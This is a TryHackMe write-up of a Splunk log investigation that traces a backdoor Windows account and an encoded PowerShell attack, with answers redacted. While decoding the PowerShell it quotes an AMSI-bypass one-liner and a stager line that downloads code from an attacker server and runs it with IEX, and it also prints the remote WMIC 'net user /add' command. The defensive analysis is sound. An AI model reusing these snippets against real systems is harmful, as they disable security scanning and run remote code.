# Investigating with Splunk | TryHackMe Writeup

- **Author:** [n1cebot](https://github.com/n1cebot)
- **Platform:** TryHackMe
- **Difficulty:** Medium
- **OS:** Windows
- **Room:** [Investigating with Splunk](https://tryhackme.com/room/investigatingwithsplunk)
- **Category:** Log Analysis
- **Tools:** Splunk, CyberChef

## Scenario

> SOC Analyst Johny has observed some anomalous behaviours in the logs of a few windows machines. It looks like the adversary has access to some of these machines and successfully created some backdoor. His manager has asked him to pull those logs from suspected hosts and ingest them into Splunk for quick investigation. Our task as SOC Analyst is to examine the logs and identify the anomalies.

The logs in this room come from a few Windows machines (Security, Sysmon and PowerShell events). The questions follow two threads: a backdoor account and a suspicious PowerShell command.

## Questions

- **Q1.** How many events were collected and Ingested in the index **main**?
- **Q2.** On one of the infected hosts, the adversary was successful in creating a backdoor user. What is the new username?
- **Q3.** On the same host, a registry key was also updated regarding the new backdoor user. What is the full path of that registry key?
- **Q4.** Examine the logs and identify the user that the adversary was trying to impersonate.
- **Q5.** What is the command used to add a backdoor user from a remote computer?
- **Q6.** How many times was the login attempt from the backdoor user observed during the investigation?
- **Q7.** What is the name of the infected host on which suspicious Powershell commands were executed?
- **Q8.** PowerShell logging is enabled on this device. How many events were logged for the malicious PowerShell execution?
- **Q9.** An encoded Powershell script from the infected host initiated a web request. What is the full URL?

## Initial Triage

First I wanted to know how much data I had. I ran a simple search on the whole `main` index, with the time range set to All time:

```spl
index=main
```

![Splunk search returning the number of events in index main](images/splunk-index-main-event-count.png)

The index had `[REDACTED]` (Q1) events.

## Backdoor Account

### Account creation

Q2 says the attacker managed to create a backdoor user, so I started with Windows Security Event ID 4720 (a user account was created). I also added the host and the time to the output:

```spl
index=main EventID=4720
| table Hostname EventTime
```

![Splunk search for Event ID 4720 with Hostname and EventTime](images/splunk-eventid-4720-hostname.png)

There was only one event, logged on `Micheal.Beaven`. I opened it and checked the `New Account` section. The `Account Name` there was the new backdoor user, `[REDACTED]` (Q2), and the `Account Domain` was `WORKSTATION6`.

![New Account section of the 4720 event](images/eventid-4720-new-account-details.png)

### Registry key

Q3 asks about a registry key that was changed on the same host for this user. I searched for Sysmon Event ID 13 (registry value set) on Micheal.Beaven, with the new username as a keyword:

```spl
index=main Hostname="Micheal.Beaven" EventID=13 [REDACTED]
```

![Splunk search for Sysmon Event ID 13 on Micheal.Beaven](images/splunk-sysmon-13-registry-search.png)

Again only one event. The value was set by `C:\windows\system32\lsass.exe`, and the `TargetObject` was:

```
HKLM\SAM\SAM\Domains\Account\Users\Names\[REDACTED]\(Default)
```

`(Default)` is just the name of the value that was set, not part of the key, so I left it out. The full path of the key is `[REDACTED]` (Q3).

![Sysmon Event ID 13 details with TargetObject](images/sysmon-13-registry-event-details.png)

### Impersonated user

The new username looked a lot like a normal first name, just with one character swapped. I listed every user in the logs to see if there was a real account with a similar name:

```spl
index=main
| stats count by User
```

![Splunk stats count by User](images/splunk-stats-count-by-user.png)

There were only four users, and one of them was a legitimate domain account, `Cybertees\[REDACTED]`. So the attacker was trying to impersonate `[REDACTED]` (Q4).

### Command used from the remote computer

Next I wanted to see how the account was actually added. I searched Sysmon Event ID 1 (process creation) for the username in the `CommandLine` field and put the host, time, process and command line in a table:

```spl
index=main EventID=1 CommandLine=*[REDACTED]*
| table Hostname UtcTime Image CommandLine
```

![Sysmon Event ID 1 events with the backdoor username in CommandLine](images/splunk-sysmon-1-commandline-search.png)

I got three events, but it's one account being created, not three. Each process in the chain got its own Sysmon event: `WMIC.exe` launched `net user /add` on the other machine, and `net.exe` passed the work to `net1.exe` (that's just how `net user` works). Both `net.exe` and `net1.exe` were logged on Micheal.Beaven. The `WMIC.exe` one is different, because `/node:WORKSTATION6` makes WMIC start the process on another machine:

```cmd
"C:\windows\System32\Wbem\WMIC.exe" /node:WORKSTATION6 process call create "net user /add [REDACTED] [REDACTED]"
```

So the command used to add the backdoor user from a remote computer was `[REDACTED]` (Q5).

The WMIC event had an empty `Hostname`, so I couldn't tell from it which machine it was run from. It ran at 12:06:01.826 UTC, about half a second before `net.exe` (12:06:02.316), and `WORKSTATION6` is also the `Account Domain` from the 4720 event. So it looks like WORKSTATION6 and Micheal.Beaven are the same machine.

### Logons from the backdoor account

To check if the attacker actually used the new account, I searched for Event ID 4624 (successful logon) and 4625 (failed logon) with the username anywhere in the event:

```spl
index=main (EventID=4624 OR EventID=4625) "*[REDACTED]*"
```

![Splunk search for 4624 and 4625 events with the backdoor username](images/splunk-logon-events-search.png)

The search returned `[REDACTED]` (Q6) events, so that's how many login attempts from the backdoor user were in the logs.

## Suspicious PowerShell

### Finding the host

For the PowerShell part I searched for a few things that often show up in malicious PowerShell: `-enc` (Base64-encoded command), `-w hidden` (hidden window), `IEX` (`Invoke-Expression`, runs a string as code) and `DownloadString` (downloads a script as a string).

```spl
index=main "*powershell.exe*" ("*-enc*" OR "*-w hidden*" OR "*IEX*" OR "*DownloadString*")
```

![Splunk search for suspicious PowerShell](images/splunk-suspicious-powershell-search.png)

I got 177 events with suspicious, encoded PowerShell commands. I opened one of them, an Event ID 800 (Pipeline Execution Details) from the `Windows PowerShell` log. The `Hostname` field shows where it ran, and `HostApplication` has the full command line:

```
C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -noP -sta -w 1 -enc <long Base64 string>
```

The window flag here is `-w 1` (the hidden window style, just written as a number), so the `-w hidden` part of my search didn't match this event. `-enc` did.

![PowerShell Event ID 800 with Hostname and the encoded command](images/splunk-powershell-event-800-details.png)

### Decoding the command

To see what the encoded command was hiding, I pasted the Base64 into CyberChef with `From Base64` and `Remove null bytes` (`-enc` takes UTF-16LE text, so after decoding every other byte is a null byte).

![CyberChef decoding the PowerShell command](images/cyberchef-decoded-powershell-script.png)

After I decoded it, it was clear this was a malicious script. The first part turns off PowerShell Script Block Logging (through `cachedGroupPolicySettings`) and breaks AMSI:

```powershell
$ReF=[Ref].AsSEMBly.GeTTyPE('System.Management.Automation.Amsi'+'Utils');$Ref.GEtFIeLd('amsiInitF'+'ailed','NonPublic,Static').SEtVALue($NULl,$tRUe);
```

The end of the script downloads data from the attacker's server, decrypts it with the key in `$K` and runs it right away with `IEX`, so nothing gets saved to disk:

```powershell
$7A6ed.HeADers.Add("Cookie","KuUzuid=VmeKV5dekg9y7k/tlFFA8b2AaIs=");$Data=$7a6ed.DowNLoadDatA($SEr+$t);$iv=$DATA[0..3];$DaTa=$dATA[4..$DaTA.LEnGtH];-JOiN[Char[]](& $R $dAta ($IV+$K))|IEX
```

### Checking the host and event types

So far I had only looked at one event, so before going further I split all the results by host and event type:

```spl
index=main "*powershell.exe*" ("*-enc*" OR "*-w hidden*" OR "*IEX*" OR "*DownloadString*")
| stats count by Hostname, EventID
```

![Suspicious PowerShell results split by Hostname and EventID](images/splunk-powershell-stats-by-host-eventid.png)

The table only had 166 of the 177 events: 74 with Event ID 4103 and 92 with Event ID 800, all from the same host. Turns out `stats ... by` skips events where one of the `by` fields is empty, so the other 11 were missing `Hostname` or `EventID` (like the WMIC event earlier, which had no `Hostname`). Every event that did have a hostname came from the same machine, so the suspicious PowerShell commands were executed on `[REDACTED]` (Q7).

### Counting the PowerShell events

The results were split between two event types with different counts (4103 and 800), so I had to pick one. Both come from PowerShell module logging, just in two different logs: 4103 goes to `Microsoft-Windows-PowerShell/Operational` and 800 to the older `Windows PowerShell` log. Q8 says PowerShell logging is enabled, and 4103 is the main module logging event, so I went with 4103 and reused my search with that Event ID:

```spl
index=main EventID=4103 "*powershell.exe*" ("*-enc*" OR "*-w hidden*" OR "*IEX*" OR "*DownloadString*")
```

![Splunk search for Event ID 4103](images/splunk-eventid-4103-count.png)

This gave `[REDACTED]` (Q8) events logged for the malicious PowerShell execution. It's a bit more than the 4103 row in the stats table, because some of the 4103 events had no `Hostname` and `stats` skipped them.

### The download URL

Going back to the decoded script, I noticed the call `DowNLoadDatA($SEr+$t)`, so the URL was split between two variables, `$ser` and `$t`.

![The DownloadData call in the decoded script](images/cyberchef-download-call.png)

`$t` wasn't encoded (`/news.php`), so I only needed to decode `$ser`, which was another Base64 string:

```powershell
$ser=$([TeXT.ENCodiNG]::UnicodE.GetStriNG([CoNVeRT]::FroMBASe64StRInG('[REDACTED]')));$t='/news.php';
```

![The $ser and $t variables](images/cyberchef-ser-variable.png)

I decoded it in CyberChef with the same recipe (`From Base64` + `Remove null bytes`) and got the server's base URL.

![CyberChef decoding $ser](images/cyberchef-decoded-ser.png)

Finally, I joined the base URL with `/news.php`, which gave the full URL `[REDACTED]` (Q9). I defanged it in CyberChef (`Defang URL`) before submitting it.

![CyberChef Defang URL](images/cyberchef-defang-url.png)

## Timeline

All times are in UTC. The 4720 and 800 events only have `EventTime`, which turned out to be UTC-4. The Sysmon 13 event has both fields (`EventTime` 08:06:02, `UtcTime` 12:06:02.420), so I just added 4 hours. I assumed the PowerShell host uses the same offset.

![EventTime and UtcTime on the same Sysmon 13 event](images/splunk-eventtime-vs-utctime.png)

- **2022-02-14 12:06:01** - `WMIC.exe` with `/node:WORKSTATION6` starts `net user /add` for the backdoor user.
- **12:06:02** - on Micheal.Beaven, `net.exe` and `net1.exe` create the account, the 4720 event is logged and `lsass.exe` writes the account's key in the SAM hive.
- **12:06:48** - encoded PowerShell is logged on the second host (from the 800 event I opened).

## Lessons learned

- `stats count by Hostname, EventID` skips events where any of those fields is empty. My table only showed 166 of the 177 PowerShell events, so on its own it couldn't prove that all of them came from one host.
- Splunk's `_time` isn't always when the event happened. Here it showed 5/11/22 for events from 2022-02-14, so the timeline had to come from fields inside the events (`EventTime`, `UtcTime`), and `EventTime` turned out to be local time (UTC-4).
